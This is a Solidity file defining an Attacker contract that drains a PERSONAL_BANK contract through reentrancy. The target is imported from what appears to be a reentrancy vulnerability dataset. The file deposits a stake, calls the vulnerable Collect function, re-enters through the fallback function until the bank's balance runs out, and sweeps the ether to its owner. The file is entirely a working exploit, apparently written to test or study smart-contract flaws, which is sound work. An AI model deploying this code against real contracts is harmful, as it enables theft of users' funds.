pragma solidity ^0.4.24;

import "../dataset/reentrancy/0x01f8c4e3fa3edeb29e514cba738d87ce8c091d3f.sol";

contract Attacker {
    PERSONAL_BANK public bank;
    uint public amount;
    address public owner;

    constructor(address _bank) public payable {
        bank = PERSONAL_BANK(_bank);
        owner = msg.sender;
    }

    function attack() public payable {
        amount = msg.value;
        // Deposit our stake so our balance >= MinSum and >= amount
        bank.Deposit.value(msg.value)();
        // Trigger the vulnerable withdrawal; re-enters via the fallback
        bank.Collect(amount);
    }

    // Reentrancy hook: called when the bank sends ether back to us
    function () public payable {
        if (address(bank).balance >= amount) {
            bank.Collect(amount);
        }
    }

    function sweep() public {
        owner.transfer(address(this).balance);
    }
}
